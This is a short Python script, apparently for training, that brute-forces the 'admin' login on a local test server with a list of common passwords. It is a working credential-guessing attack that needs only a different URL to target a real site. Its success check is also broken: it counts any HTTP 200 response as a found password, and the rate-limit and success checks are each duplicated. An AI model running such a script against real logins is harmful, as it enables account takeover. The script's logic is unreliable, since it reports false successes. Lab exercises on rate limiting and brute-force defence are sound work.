#function of brute force simulator
def brute_force_simu(url,username,passwordlist):
    import requests

    for password in passwordlist:
        response = requests.post(url,
            data={'username': username, 'password': password},
            timeout=5)

        if "Login successful" in response.text or response.status_code == 200:
            print(f"Password found: {password}")
            return password

        if response.status_code == 429:
            print("Rate limit triggered. Further attempts are blocked.")
            return None

        if response.status_code == 429:
            print("Rate limit triggered. Further attempts are blocked.")
            return None

        if response.status_code == 200 and "Login successful" in response.text:
            print(f"Password found: {password}")
            return password    

    print("Password not found in the provided list.")
    return None

#training password list
passwordlist = ["123456", "password", "admin", "letmein", "training123"]

#actually run the brute force simulator against the local server
brute_force_simu(
    "http://127.0.0.1:5000/login",
    "admin",
    passwordlist
)